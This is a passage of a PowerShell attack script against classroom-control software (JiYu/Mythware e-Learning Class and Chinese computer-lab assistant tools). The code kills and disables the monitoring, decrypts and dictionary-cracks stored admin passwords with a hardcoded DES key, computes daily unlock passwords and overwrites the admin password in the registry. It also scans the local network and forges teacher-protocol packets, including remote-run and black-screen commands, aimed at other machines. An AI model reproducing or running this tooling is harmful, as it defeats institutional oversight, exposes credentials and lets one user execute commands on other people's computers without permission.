        if ($i1 -lt 0 -or $i2 -lt 0) { Write-Out 'hosts 里没有屏蔽块' ; return $false }
        if ($DryRun) { Write-Out '[DryRun] 将移除 hosts 屏蔽块' ; return $true }
        $new = $text.Substring(0, $i1) + $text.Substring($i2 + $end.Length).TrimStart("`r", "`n")
        try { [System.IO.File]::WriteAllText($real, $new, (New-Object System.Text.UTF8Encoding($false))); Write-Out 'hosts 屏蔽已移除' ok; return $true }
        catch { Write-Out ('写 hosts 失败：' + $_.Exception.Message) warn; return $false }
    }

    if ($text.Contains($begin)) { Write-Out 'hosts 已经屏蔽过' ; return $true }
    $block = @"
$begin
127.0.0.1 mythware.com
127.0.0.1 www.mythware.com
127.0.0.1 topdomain.com
127.0.0.1 legendclass.com
127.0.0.1 www.legendclass.com
$end
"@
    if ($DryRun) { Write-Out '[DryRun] 将写入 hosts 屏蔽块' ; return $true }
    try {
        [System.IO.File]::WriteAllText($real, $text.TrimEnd() + "`r`n" + $block + "`r`n", (New-Object System.Text.UTF8Encoding($false)))
        ipconfig /flushdns | Out-Null
        Write-Out 'hosts 屏蔽已写入并刷新 DNS' ok
        return $true
    } catch { Write-Out ('写 hosts 失败（需管理员）：' + $_.Exception.Message) warn; return $false }
}

function Invoke-DefenseAll {
    Write-Section '本机防御（纯 PowerShell）'
    $targets = Get-TargetProcesses
    if ($targets.Count -eq 0) { Write-Out '未发现极域/机房助手/传奇/联想进程' }
    else { $targets | Format-Table Name, Id, Kind, Started -AutoSize | Out-String | Write-Host }
    $k = Invoke-KillTargets
    $a = Clear-TargetAutostart
    $l = Clear-ToolLocks
    $w = 0
    if (-not $NoPInvoke) { $w = Invoke-WindowizeAll }
    Write-Host ''
    Write-Out ("完成：结束进程 {0} 个、清理自启动 {1} 项、解开限制 {2} 处、窗口化 {3} 个" -f $k, $a, $l, $w) ok
    return [pscustomobject]@{ Killed = $k; Autostart = $a; Locks = $l; Windows = $w }
}

# ══════════════════════════════════════════════════════════════════
#  密码
# ══════════════════════════════════════════════════════════════════
function ConvertTo-Base7 {
    param([int64]$Value)
    if ($Value -eq 0) { return '0' }
    $sb = New-Object System.Text.StringBuilder
    $v = $Value
    while ($v -gt 0) {
        [void]$sb.Insert(0, [string]($v % 7))
        $v = [math]::Floor($v / 7)
    }
    return $sb.ToString()
}

function Get-MachineAscii {
    param([string]$Computer = $env:COMPUTERNAME)
    if ([string]::IsNullOrEmpty($Computer)) { return 65 }
    return [int][char]$Computer.Substring($Computer.Length - 1, 1)
}

# ══════════════════════════════════════════════════════════════════
#  v3.7.1：真机 10.2+ 用户密码（与主程序同一算法和注册表边界）
#  权威校验值 HKLM(64)\SOFTWARE\zz；HKCU\Software\n 只是可能陈旧的候选缓存。
# ══════════════════════════════════════════════════════════════════
function Get-JykAssistantCommonCandidates {
    return @(
        'admin123', '114514', '123456', '12345678', '123456789', '1234567890', '111111', '000000',
        '888888', '666666', '123123', '123321', '5201314', 'abc123', 'abc123456', 'a123456', '123456a',
        'password', 'Password1', 'admin', 'admin888', 'Admin123', 'Admin@123', 'admin@123', 'admin123456',
        'qwerty', 'qwerty123', 'qwer1234', '123qwe', '1qaz2wsx', 'jfglzs', 'jfglzs123', 'jiyu123'
    )
}

function Test-JykAssistantIdentity {
    param([string]$Name, [string]$Path = '', [string]$Title = '')
    $known = @('机房管理助手', '机房小助手', '课堂小助手', 'jfglzs', 'Assistant', 'JFAssistant', '机房助手')
    if ($known -contains $Name) { return $true }
    if ($Name -ne 'about') { return $false }
    # S 模式下不把任意 about.exe 当成助手；只认可信的 GUI 标题或官方三件套同目录证据。
    if ($Title -and $Title -match '(机房|课堂).{0,12}助手') { return $true }
    if (-not $Path) { return $false }
    try {
        $dir = [System.IO.Path]::GetDirectoryName($Path)
        return ([System.IO.File]::Exists([System.IO.Path]::Combine($dir, 'set.exe')) -and
                [System.IO.File]::Exists([System.IO.Path]::Combine($dir, 'jfglzs.exe')))
    } catch { return $false }
}

function ConvertTo-JykAssistantCipher {
    param([AllowEmptyString()][string]$Plain)
    $des = [System.Security.Cryptography.DES]::Create()
    try {
        $des.Mode = [System.Security.Cryptography.CipherMode]::CBC
        $des.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7
        $des.Key = [System.Text.Encoding]::ASCII.GetBytes('zm2025jf')
        $des.IV = [System.Text.Encoding]::ASCII.GetBytes('m2025jfg')
        $raw = [System.Text.Encoding]::UTF8.GetBytes($Plain)
        $tr = $des.CreateEncryptor()
        try { $out = $tr.TransformFinalBlock($raw, 0, $raw.Length) } finally { $tr.Dispose() }
        return [Convert]::ToBase64String($out)
    } finally { $des.Dispose() }
}

function ConvertFrom-JykAssistantCipher {
    param([AllowEmptyString()][string]$Cipher)
    if ($Cipher -notmatch '^[A-Za-z0-9+/]+={0,2}$' -or ($Cipher.Length % 4) -ne 0) { return $null }
    $des = [System.Security.Cryptography.DES]::Create()
    try {
        $des.Mode = [System.Security.Cryptography.CipherMode]::CBC
        $des.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7
        $des.Key = [System.Text.Encoding]::ASCII.GetBytes('zm2025jf')
        $des.IV = [System.Text.Encoding]::ASCII.GetBytes('m2025jfg')
        $raw = [Convert]::FromBase64String($Cipher)
        if ([Convert]::ToBase64String($raw) -cne $Cipher) { return $null }
        $tr = $des.CreateDecryptor()
        try { $plain = $tr.TransformFinalBlock($raw, 0, $raw.Length) } finally { $tr.Dispose() }
        $strict = New-Object System.Text.UTF8Encoding($false, $true)
        $text = $strict.GetString($plain)
        if ((Test-JykAssistantPasswordText $text)) { return $null }
        return $text
    } catch { return $null } finally { $des.Dispose() }
}

function Test-JykAssistantPasswordText {
    param([AllowEmptyString()][string]$Plain)
    if ($null -eq $Plain -or $Plain.Length -lt 6 -or $Plain.Length -gt 127) { return '长度须为 6..127' }
    foreach ($ch in $Plain.ToCharArray()) { if ([int]$ch -lt 32 -or [int]$ch -gt 126) { return '仅允许 ASCII 32..126' } }
    return ''
}

function Get-JykAssistantDigest {
    param([Parameter(Mandatory)][string]$Plain)
    if ((Test-JykAssistantPasswordText $Plain)) { throw '口令不满足 6..127 个可打印 ASCII 字符' }
    $cipher = ConvertTo-JykAssistantCipher $Plain
    $md5 = [System.Security.Cryptography.MD5]::Create()
    try { $h = $md5.ComputeHash([System.Text.Encoding]::ASCII.GetBytes($cipher)) } finally { $md5.Dispose() }
    $hex = -join ($h | ForEach-Object { $_.ToString('x2') })
    return $hex.Substring(10, 20)
}

function Test-JykAssistantDigest {
    param([string]$Plain, [string]$Authority)
    if ($Authority -notmatch '^[0-9a-f]{20}$') { return $false }
    if (Test-JykAssistantPasswordText $Plain) { return $false }
    try { return ((Get-JykAssistantDigest $Plain) -ceq $Authority) } catch { return $false }
}

function Get-JykRegValue {
    param([Microsoft.Win32.RegistryHive]$Hive, [Microsoft.Win32.RegistryView]$View, [string]$SubKey, [string]$Name)
    $base = $null; $key = $null
    try {
        $base = [Microsoft.Win32.RegistryKey]::OpenBaseKey($Hive, $View)
        $key = $base.OpenSubKey($SubKey, $false)
        if ($null -eq $key) { return $null }
        return [string]$key.GetValue($Name, '', [Microsoft.Win32.RegistryValueOptions]::DoNotExpandEnvironmentNames)
    } catch { return $null } finally { if ($key) { $key.Dispose() }; if ($base) { $base.Dispose() } }
}

function Get-JykAssistantPassword {
    <# 解出 n 仅是候选；必须与权威 zz 匹配。支持内置弱口令与可选 UTF-8 行字典，绝不写注册表。 #>
    param([string]$DictionaryPath = '')
    $authority = Get-JykRegValue ([Microsoft.Win32.RegistryHive]::LocalMachine) ([Microsoft.Win32.RegistryView]::Registry64) 'SOFTWARE' 'zz'
    if ($authority -notmatch '^[0-9a-f]{20}$') {
        return [pscustomobject]@{ Success = $false; Password = ''; Authority = [string]$authority; Tested = 0; Candidate = ''; Message = "权威 HKLM(64)\\SOFTWARE\\zz 缺失或格式不符：[$authority]" }
    }
    $cacheCipher = Get-JykRegValue ([Microsoft.Win32.RegistryHive]::CurrentUser) ([Microsoft.Win32.RegistryView]::Registry64) 'Software' 'n'
    $candidate = $null; $tested = 0
    if ($cacheCipher) {
        $candidate = ConvertFrom-JykAssistantCipher $cacheCipher
        if ($null -ne $candidate) {
            $tested++
            if (Test-JykAssistantDigest $candidate $authority) {
                return [pscustomobject]@{ Success = $true; Password = $candidate; Authority = $authority; Tested = $tested; Candidate = $candidate; Message = 'n 解出的候选与权威 zz 校验一致' }
            }
        }
    }
    foreach ($p in (Get-JykAssistantCommonCandidates)) {
        $tested++
        if (Test-JykAssistantDigest $p $authority) {
            return [pscustomobject]@{ Success = $true; Password = $p; Authority = $authority; Tested = $tested; Candidate = $(if ($candidate) { $candidate } else { '' }); Message = '内置字典与权威 zz 校验命中' }
        }
    }
    if ($DictionaryPath) {
        if (-not [System.IO.File]::Exists($DictionaryPath)) {
            return [pscustomobject]@{ Success = $false; Password = ''; Authority = $authority; Tested = $tested; Candidate = [string]$candidate; Message = ('缓存候选未获确认，字典不存在：' + $DictionaryPath) }
        }
        foreach ($p in [System.IO.File]::ReadAllLines($DictionaryPath, [System.Text.Encoding]::UTF8)) {
            if (Test-JykAssistantPasswordText $p) { continue }
            $tested++
            if (Test-JykAssistantDigest $p $authority) {
                return [pscustomobject]@{ Success = $true; Password = $p; Authority = $authority; Tested = $tested; Candidate = $(if ($candidate) { $candidate } else { '' }); Message = '外部字典与权威 zz 校验命中' }
            }
        }
    }
    $note = if ($candidate) { "n 解出候选 [$candidate]，但与 zz 不符（缓存可能陈旧）" } else { 'n 缺失、不可逆或不是真机 10.2 信封' }
    return [pscustomobject]@{ Success = $false; Password = ''; Authority = $authority; Tested = $tested; Candidate = [string]$candidate; Message = ("{0}；已核验 {1} 个候选未命中（不证明不存在其他口令）" -f $note, $tested) }
}

function Set-JykAssistantPassword {
    <# 写 HKLM64\SOFTWARE\zz 与两视图 HKCU\Software\n；先完整读取旧快照，再写；回读不符或异常时恢复并复核旧值。 #>
    param([Parameter(Mandatory)][string]$Password, [switch]$DryRun)
    $err = Test-JykAssistantPasswordText $Password
    if ($err) { throw ('口令不合法：' + $err) }
    $cipher = ConvertTo-JykAssistantCipher $Password
    $digest = Get-JykAssistantDigest $Password
    if ($DryRun) { return [pscustomobject]@{ Success = $true; DryRun = $true; Verified = $false; Password = $Password; Cipher = $cipher; Digest = $digest; Views = 0; Message = 'DryRun：仅计算，未写注册表' } }
    $zzBase = $null; $snapZz = $false; $snapN = $false; $wroteZz = $false; $wroteN = $false
    $saved = @{ zzExists = $false; zz = $null; n64Exists = $false; n64 = $null; n32Exists = $false; n32 = $null }
    try {
        $hk = [Microsoft.Win32.RegistryKey]::OpenBaseKey('LocalMachine','Registry64')
        try { $zzBase = $hk.OpenSubKey('SOFTWARE',$true); if ($null -eq $zzBase) { throw '无法以写权限打开 HKLM(64)\SOFTWARE' } } finally { if ($hk) { $hk.Dispose() } }
        $saved.zzExists = (@($zzBase.GetValueNames()) -contains 'zz')
        if ($saved.zzExists) { $saved.zz = $zzBase.GetValue('zz',$null,[Microsoft.Win32.RegistryValueOptions]::DoNotExpandEnvironmentNames) }
        $snapZz = $true
        foreach ($vn in @('64','32')) {
            $cu = [Microsoft.Win32.RegistryKey]::OpenBaseKey('CurrentUser', ('Registry' + $vn))
            try { $sk = $cu.OpenSubKey('Software',$true); if ($null -eq $sk) { throw ('无法以写权限打开 HKCU(' + $vn + ')\Software') }; try { $saved['n'+$vn+'Exists'] = (@($sk.GetValueNames()) -contains 'n'); if ($saved['n'+$vn+'Exists']) { $saved['n'+$vn] = $sk.GetValue('n',$null,[Microsoft.Win32.RegistryValueOptions]::DoNotExpandEnvironmentNames) } } finally { if ($sk) { $sk.Dispose() } } } finally { if ($cu) { $cu.Dispose() } }
        }
        $snapN = $true
        $zzBase.SetValue('zz',$digest,[Microsoft.Win32.RegistryValueKind]::String); $wroteZz = $true
        $views = 0
        foreach ($vn in @('64','32')) {
            $cu = [Microsoft.Win32.RegistryKey]::OpenBaseKey('CurrentUser', ('Registry' + $vn))
            try { $sk = $cu.OpenSubKey('Software',$true); try { $wroteN = $true; $sk.SetValue('n',$cipher,[Microsoft.Win32.RegistryValueKind]::String); if ([string]$sk.GetValue('n','',[Microsoft.Win32.RegistryValueOptions]::DoNotExpandEnvironmentNames) -ceq $cipher) { $views++ } } finally { if ($sk) { $sk.Dispose() } } } finally { if ($cu) { $cu.Dispose() } }
        }
        $back = [string]$zzBase.GetValue('zz','',[Microsoft.Win32.RegistryValueOptions]::DoNotExpandEnvironmentNames)
        if (($back -ceq $digest) -and ($views -eq 2)) { return [pscustomobject]@{ Success = $true; DryRun = $false; Verified = $true; RolledBack = $false; Password = $Password; Cipher = $cipher; Digest = $digest; Views = $views; Message = '已写 zz 与两视图 n 并回读一致；请重新打开真实 about.exe，在退出框输入新口令验收' } }
        throw '回读不一致'
    } catch {
        $writeError = $_.Exception.Message; $restored = $true
        if ($wroteZz -and $snapZz) {
            try { if ($saved.zzExists) { $zzBase.SetValue('zz',$saved.zz,[Microsoft.Win32.RegistryValueKind]::String) } else { $zzBase.DeleteValue('zz',$false) }; $now = $zzBase.GetValueNames(); $nowExists = (@($now) -contains 'zz'); if ($nowExists -ne $saved.zzExists) { $restored = $false }; if ($saved.zzExists -and ([string]$zzBase.GetValue('zz','',[Microsoft.Win32.RegistryValueOptions]::DoNotExpandEnvironmentNames) -cne [string]$saved.zz)) { $restored = $false } } catch { $restored = $false }
        }
        if ($wroteN -and $snapN) {
            foreach ($vn in @('64','32')) {
                try { $cu = [Microsoft.Win32.RegistryKey]::OpenBaseKey('CurrentUser', ('Registry' + $vn)); try { $sk = $cu.OpenSubKey('Software',$true); if ($null -eq $sk) { $restored = $false } else { try { if ($saved['n'+$vn+'Exists']) { $sk.SetValue('n',$saved['n'+$vn],[Microsoft.Win32.RegistryValueKind]::String) } else { $sk.DeleteValue('n',$false) }; $existsNow = (@($sk.GetValueNames()) -contains 'n'); if ($existsNow -ne $saved['n'+$vn+'Exists'] -or ($existsNow -and ([string]$sk.GetValue('n','',[Microsoft.Win32.RegistryValueOptions]::DoNotExpandEnvironmentNames) -cne [string]$saved['n'+$vn]))) { $restored = $false } } finally { if ($sk) { $sk.Dispose() } } } } finally { if ($cu) { $cu.Dispose() } } } catch { $restored = $false }
            }
        }
        return [pscustomobject]@{ Success = $false; DryRun = $false; Verified = $false; RolledBack = ($restored -and ($wroteZz -or $wroteN)); Password = $Password; Cipher = $cipher; Digest = $digest; Views = 0; Message = ('写入失败：' + $writeError + '；旧值恢复=' + $restored) }
    } finally { if ($zzBase) { $zzBase.Dispose() } }
}

function Get-JfglzsSet {
    <# 机房小助手临时密码：按官方版本区间的 5 个算法 #>
    param([datetime]$Day = (Get-Date), [int]$AsciiChar = 0)
    if ($AsciiChar -le 0) { $AsciiChar = Get-MachineAscii }
    $y = $Day.Year; $m = $Day.Month; $d = $Day.Day
    $base = 16 * ($y * 91 + $m * 13 + $d * 57)
    $v0 = '8' + [string]$base
    $v1 = '8' + [string]($base + 11)
    $v2 = $y * 789 + $m * 123 + $d * 456 + 111
    $v3 = [Convert]::ToString($v2, 8)
    $v4 = ConvertTo-Base7 ([int64]($m * 159 + $d * 357 + $AsciiChar * 258))
    return @(
        [pscustomobject]@{ Range = '7.x ~ 10.1'; Formula = 'v0'; Password = $v0; Note = '''8'' + 16×(y×91+m×13+d×57)' }
        [pscustomobject]@{ Range = '10.1 ~ 11.0'; Formula = 'v1'; Password = $v1; Note = '''8'' + 16×(…) + 11' }
        [pscustomobject]@{ Range = '11.0 ~ 11.06'; Formula = 'v2'; Password = [string]$v2; Note = 'y×789+m×123+d×456+111' }
        [pscustomobject]@{ Range = '11.06 (250921)'; Formula = 'v3'; Password = $v3; Note = 'v2 的八进制' }
        [pscustomobject]@{ Range = '11.06 (250926) 及 12.x'; Formula = 'v4'; Password = $v4; Note = ("七进制 m×159+d×357+A×258，A={0} '{1}'" -f $AsciiChar, [char]$AsciiChar) }
    )
}

function Decode-Knock {
    param([byte[]]$Buffer)
    if (-not $Buffer -or $Buffer.Length -lt 8) { return '' }
    $copy = [byte[]]$Buffer.Clone()
    # 学生机 2026-12-17 实测修正：两个密钥都作用在同一个 4 字节双字上（0x50434C45 ^ 0x454C4350 = 0x150F0F15）。
    # 旧写法把 0x504C4345 用在了第 i 个双字、0x454C4350 用在了第 i+4 字节的下一个双字 -> 解出乱码。
    for ($i = 0; $i + 4 -le $copy.Length; $i += 4) {
        for ($j = 0; $j -lt 4; $j++) { $copy[$i + $j] = $copy[$i + $j] -bxor [byte]((0x50434C45 -shr (8 * $j)) -band 0xFF) }
        for ($j = 0; $j -lt 4; $j++) { $copy[$i + $j] = $copy[$i + $j] -bxor [byte]((0x454C4350 -shr (8 * $j)) -band 0xFF) }
    }
    $off = [int]$copy[0]
    if ($off -le 0 -or ($off + 2) -gt $copy.Length) { return '' }
    $sb = New-Object System.Text.StringBuilder
    for ($i = $off; $i + 1 -lt $copy.Length; $i += 2) {
        $c = [int]$copy[$i] -bor ([int]$copy[$i + 1] -shl 8)
        if ($c -eq 0) { break }
        [void]$sb.Append([char]$c)
    }
    return $sb.ToString()
}

function Read-JiYuPwd {
    <# 读极域卸载密码（明文 "Passwd"+pwd）与 Knock 学生端口令 #>
    $paths = @(
        'SOFTWARE\TopDomain\e-Learning Class Standard\1.00',
        'SOFTWARE\Wow6432Node\TopDomain\e-Learning Class Standard\1.00',
        'SOFTWARE\TopDomain\e-Learning Class',
        'SOFTWARE\Wow6432Node\TopDomain\e-Learning Class',
        'SOFTWARE\Mythware\e-Learning Class Standard\1.00',
        'SOFTWARE\Wow6432Node\Mythware\e-Learning Class Standard\1.00',
        'SOFTWARE\Mythware\e-Learning Class Standard\2.00',
        'SOFTWARE\Mythware\ClassHub',
        'SOFTWARE\TopDomain\e-Learning Class\Student',
        'SOFTWARE\Wow6432Node\TopDomain\e-Learning Class\Student',
        'SOFTWARE\TopDomain\e-Learning Class V6.0\Student',
        'SOFTWARE\Wow6432Node\TopDomain\e-Learning Class V6.0\Student'
    )
    $hits = @()
    foreach ($p in $paths) {
        $full = 'HKLM:\' + $p
        if (-not (Test-Path -LiteralPath $full)) { continue }
        foreach ($name in @('UninstallPasswd', 'Passwd', 'Knock', 'Knock1')) {
            try {
                $v = (Get-ItemProperty -LiteralPath $full -Name $name -ErrorAction Stop).$name
            } catch { continue }
            if ($null -eq $v) { continue }
            if ($v -is [byte[]]) {
                $dec = Decode-Knock $v
                if ($dec) { $hits += [pscustomobject]@{ Key = $p; Name = $name; Password = $dec; Kind = 'Knock 解密' } }
                else { $hits += [pscustomobject]@{ Key = $p; Name = $name; Password = ('<' + $v.Length + ' 字节，未解出>'); Kind = '字节值' } }
            } else {
                $s = [string]$v
                if ($s.StartsWith('Passwd')) { $s = $s.Substring(6) }
                $hits += [pscustomobject]@{ Key = $p; Name = $name; Password = $s; Kind = '明文' }
            }
        }
    }
    return $hits
}

function Show-Pwd {
    Write-Section ('机房小助手临时密码 —— ' + $Date.ToString('yyyy-MM-dd'))
    $a = if ($Ascii -gt 0) { $Ascii } else { Get-MachineAscii }
    Write-Out ("计算机名末位字符 A = {0} '{1}'" -f $a, [char]$a)
    Get-JfglzsSet -Day $Date -AsciiChar $a | Format-Table Range, Formula, Password, Note -AutoSize | Out-String | Write-Host

    Write-Section '极域电子教室口令（卸载密码 / Knock）'
    $hits = Read-JiYuPwd
    if ($hits.Count -eq 0) { Write-Out '注册表里没有极域口令（本机可能没装极域）' }
    else { $hits | Format-Table Key, Name, Kind, Password -AutoSize | Out-String | Write-Host }

    Write-Section '机房管理助手 v10.2+ 真实用户密码（zz 权威校验）'
    $asst = Get-JykAssistantPassword -DictionaryPath $Wordlist
    if ($asst.Success) { Write-Out ("已恢复真实用户密码：{0}；zz={1}，核验 {2} 个候选" -f $asst.Password, $asst.Authority, $asst.Tested) ok }
    else { Write-Out ("未确认：{0}" -f $asst.Message) warn }
    Write-Out '修改/重置请用 GUI 或 Set-JykAssistantPassword；写入后必须在真实 about.exe 退出框实测。'
    return [pscustomobject]@{ Jfglzs = (Get-JfglzsSet -Day $Date -AsciiChar $a); JiYu = $hits; Assistant = $asst }
}

# ══════════════════════════════════════════════════════════════════
#  扫描
# ══════════════════════════════════════════════════════════════════
function Expand-TargetSpec {
    param([string[]]$Spec)
    $out = @()
    foreach ($s in $Spec) {
        if ([string]::IsNullOrWhiteSpace($s)) { continue }
        $s = $s.Trim()
        if ($s -match '^(\d+\.\d+\.\d+)\.(\d+)-(\d+)$') {
            $pre = $Matches[1]; $a = [int]$Matches[2]; $b = [int]$Matches[3]
            for ($i = $a; $i -le $b; $i++) { $out += "$pre.$i" }
        } elseif ($s -match '^(\d+\.\d+\.\d+)\.\*$') {
            $pre = $Matches[1]
            for ($i = 1; $i -le 254; $i++) { $out += "$pre.$i" }
        } else { $out += $s }
    }
    return $out | Select-Object -Unique
}

function Get-LocalSubnets {
    $out = @()
    try {
        foreach ($ip in ([System.Net.Dns]::GetHostAddresses([System.Net.Dns]::GetHostName()) | Where-Object { $_.AddressFamily -eq 'InterNetwork' })) {
            $b = $ip.GetAddressBytes()
            if ($b[0] -eq 169) { continue }
            $out += ("{0}.{1}.{2}" -f $b[0], $b[1], $b[2])
        }
    } catch { }
    return $out | Select-Object -Unique
}

function Get-ArpHosts {
    $out = @()
    try {
        $lines = & arp -a 2>$null
        foreach ($l in $lines) {
            if ($l -match '^\s*(\d+\.\d+\.\d+\.\d+)\s+([0-9a-fA-F-]{17})\s+(\S+)') {
                $out += [pscustomobject]@{ Ip = $Matches[1]; Mac = $Matches[2]; Type = $Matches[3] }
            }
        }
    } catch { }
    return $out
}

function Invoke-LanScan {
    param([string[]]$Spec = @(), [switch]$Quiet)
    if ($Spec.Count -eq 0) { $Spec = Get-LocalSubnets | ForEach-Object { $_ + '.1-254' } }
    $ips = Expand-TargetSpec $Spec
    if ($ips.Count -eq 0) { Write-Out '没有可扫描的地址' warn; return @() }
    if (-not $Quiet) { Write-Out ("扫描 {0} 个地址（超时 {1}ms，并发由 .NET 调度）" -f $ips.Count, $Timeout) step }

    $tasks = New-Object System.Collections.ArrayList
    foreach ($ip in $ips) {
        # Ping 在受限环境（沙箱/禁用 ICMP）可能直接抛异常，此时仍登记该地址，
        # 后面靠 ARP 缓存 + 本机地址兜底判断，不会把整台机器漏掉。
        $pingTask = $null
        try {
            $p = New-Object System.Net.NetworkInformation.Ping
            $pingTask = $p.SendPingAsync($ip, $Timeout)
        } catch { $pingTask = $null }
        [void]$tasks.Add([pscustomobject]@{ Ip = $ip; Task = $pingTask })
    }
    $arp = @{}
    foreach ($a in (Get-ArpHosts)) { $arp[$a.Ip] = $a.Mac }
    # 本机自己的地址一律视为在线（沙箱/部分机房禁止 ICMP 回环，Ping 不可靠）
    $selfIps = @()
    try {
        $selfIps = @([System.Net.Dns]::GetHostAddresses([System.Net.Dns]::GetHostName()) |
            Where-Object { $_.AddressFamily -eq 'InterNetwork' } |
            ForEach-Object { $_.IPAddressToString })
    } catch { }
    # 注意：必须用 @() 包一层，否则单个元素时 += 会变成字符串拼接，-contains 永远失败
    $selfIps = @($selfIps) + @('127.0.0.1')

    $alive = @()
    foreach ($t in $tasks) {
        $isSelf = ($selfIps -contains $t.Ip)
        $ok = $false
        if ($null -ne $t.Task) {
            try {
                $t.Task.Wait(($Timeout + 500)) | Out-Null
                $ok = ($t.Task.Status -eq 'RanToCompletion' -and $t.Task.Result.Status -eq 'Success')
            } catch { $ok = $false }
        }
        if ($ok -or $arp.ContainsKey($t.Ip) -or $isSelf) {
            $name = ''
            try { $name = [System.Net.Dns]::GetHostEntry($t.Ip).HostName } catch { }
            $alive += [pscustomobject]@{
                Ip     = $t.Ip
                Mac    = $(if ($arp.ContainsKey($t.Ip)) { $arp[$t.Ip] } else { '' })
                Host   = $(if ($isSelf) { $env:COMPUTERNAME } else { $name })
                Ping   = ($ok -or $isSelf)
                Self   = $isSelf
                Kind   = 'unknown'
            }
        }
    }
    $alive = $alive | Sort-Object { [version]($_.Ip) }
    if (-not $Quiet) {
        Write-Out ("发现 {0} 台在线（含 ARP 缓存命中）" -f @($alive).Count) ok
        if (@($alive).Count -gt 0) { $alive | Format-Table Ip, Mac, Host, Ping -AutoSize | Out-String | Write-Host }
    }
    return $alive
}

# ══════════════════════════════════════════════════════════════════
#  极域协议包（与主程序 JiYuPacket 逐字节一致）
# ══════════════════════════════════════════════════════════════════
function Get-IpBytes([string]$Ip) {
    $p = $Ip.Split('.')
    return [byte[]]@([byte]$p[0], [byte]$p[1], [byte]$p[2], [byte]$p[3])
}
function New-Guid16 {
    $b = New-Object byte[] 16
    (New-Object System.Random).NextBytes($b)
    return $b
}
function Utf16-Pad([string]$Text, [int]$PadTo) {
    $b = New-Object byte[] $PadTo
    if ($null -eq $Text) { return $b }
    $src = [System.Text.Encoding]::Unicode.GetBytes($Text)
    $max = $PadTo - 2
    if ($max -lt 0) { $max = 0 }
    $n = [Math]::Min($src.Length, $max)
    if ($n -gt 0) { [Array]::Copy($src, 0, $b, 0, $n) }
    return $b
}
function Set-U32([byte[]]$Buf, [int]$Off, [int64]$Value) {
    # 注意：PowerShell 5.1 里 0x80000000 会被解析成 int32 -2147483648，
    # 因此这里按 64 位接收再截低 32 位，避免 "无法转换为 UInt32" 的报错。
    $u = [uint32]($Value -band 0xFFFFFFFFL)
    $bytes = [BitConverter]::GetBytes($u)
    [Array]::Copy($bytes, 0, $Buf, $Off, 4)
}

function New-DmocPacket {
    param([uint32]$CmdId, [string]$TeacherIp, [string]$Text = '', [string]$Arguments = '', [uint32]$Countdown = 0, [switch]$Force, [uint32]$ShowMode = 0)
    # 与 Core/Protocol/JiYuPacket.cs 及已抓包验证的 V6 模板一致：
    # @8 的 bodyLen 只是头后面的正文字节数，线上总长必须再加 28B DMOC 头。
    # 消息 926+28=954，远程运行 878+28=906，电源/关闭应用 554+28=582。
    $bodyLen = 0x22A
    if ($CmdId -eq 0x05) { $bodyLen = 0x39E }
    if ($CmdId -eq 0x0F) { $bodyLen = 0x36E }
    $head = New-Object byte[] 28
    [System.Text.Encoding]::ASCII.GetBytes('DMOC').CopyTo($head, 0)
    Set-U32 $head 4 0x00010000
    Set-U32 $head 8 $bodyLen
    (New-Guid16).CopyTo($head, 12)

    $body = New-Object byte[] $bodyLen
    Set-U32 $body 0 20000
    (Get-IpBytes $TeacherIp).CopyTo($body, 4)
    $port = 541
    $category = 0x200
    if ($CmdId -eq 0x05) { $port = 913; $category = 0x800 }
    if ($CmdId -eq 0x0F) { $port = 865 }
    Set-U32 $body 8 $port
    Set-U32 $body 12 $port
    Set-U32 $body 16 $category
    Set-U32 $body 20 0

    if ($CmdId -eq 0x0F) {
        # 正文偏移 + 28B 头 = 线上 @60 命令路径（512B）、@572 参数（320B）、@892/@896 两个哨兵。
        # 真实 V6 学生端要求尾两 DWORD 都为 1；不是把整条命令行塞进命令路径字段。
        Set-U32 $body 24 0x0F
        Set-U32 $body 28 1
        (Utf16-Pad $Text 512).CopyTo($body, 32)
        (Utf16-Pad $Arguments 320).CopyTo($body, 544)
        if ($ShowMode -eq 0) { Set-U32 $body 864 1 } else { Set-U32 $body 864 $ShowMode }
        Set-U32 $body 868 1
    } elseif ($CmdId -eq 0x05) {
        Set-U32 $body 24 0x05
        (Utf16-Pad $Text ($bodyLen - 28)).CopyTo($body, 28)
    } else {
        $cid = $CmdId
        if ($Force) { $cid = $cid -bor 0x10000000 }
        Set-U32 $body 24 $cid
        Set-U32 $body 28 $Countdown
        Set-U32 $body 32 1
        Set-U32 $body 36 0
        if ($Text) { (Utf16-Pad $Text ($bodyLen - 40)).CopyTo($body, 40) }
    }

    $pkt = New-Object byte[] ($head.Length + $body.Length)
    $head.CopyTo($pkt, 0)
    $body.CopyTo($pkt, $head.Length)
    return $pkt
}

function New-BlackScreenPacket {
    param([string]$TeacherIp, [switch]$Restore)
    if (-not $Restore) {
        $b = New-Object byte[] 55
        [System.Text.Encoding]::ASCII.GetBytes('MESS').CopyTo($b, 0)
        Set-U32 $b 4 1; Set-U32 $b 8 1
        (Get-IpBytes $TeacherIp).CopyTo($b, 12)
        Set-U32 $b 16 0x27; Set-U32 $b 20 0x20; Set-U32 $b 24 0x80000000
        Set-U32 $b 28 1; Set-U32 $b 32 1; Set-U32 $b 36 10; Set-U32 $b 40 0; Set-U32 $b 44 0x0000FFFF
        return $b
    }
    $r = New-Object byte[] 29
    [System.Text.Encoding]::ASCII.GetBytes('MESS').CopyTo($r, 0)
    Set-U32 $r 4 1; Set-U32 $r 8 1
    (Get-IpBytes $TeacherIp).CopyTo($r, 12)
    Set-U32 $r 16 0x0D; Set-U32 $r 20 0x20; Set-U32 $r 24 0x90000000
    return $r
}

function New-NancPacket {
    param([string]$StudentIp, [string]$ComputerName, [uint16]$StudentPort = 20000)
    $pkt = New-Object byte[] 144
    [System.Text.Encoding]::ASCII.GetBytes('NANC').CopyTo($pkt, 0)
    Set-U32 $pkt 4 0x00010000
    Set-U32 $pkt 8 144
    Set-U32 $pkt 12 1
    $pkt[28] = [byte]($StudentPort -band 0xFF)
    $pkt[29] = [byte]($StudentPort -shr 8)
    (Get-IpBytes $StudentIp).CopyTo($pkt, 32)
    (Utf16-Pad $ComputerName 60).CopyTo($pkt, 60)
    return $pkt
}

function Send-UdpPacket {
    param([string[]]$Ips, [byte[]]$Packet, [int]$Port = 4705, [int]$DelayMs = 8)
    $sent = 0
    if ($DryRun) { Write-Out ("[DryRun] 将把 {0} 字节包发往 {1}:{2}" -f $Packet.Length, ($Ips -join ','), $Port); return 0 }
    $udp = New-Object System.Net.Sockets.UdpClient
    try {
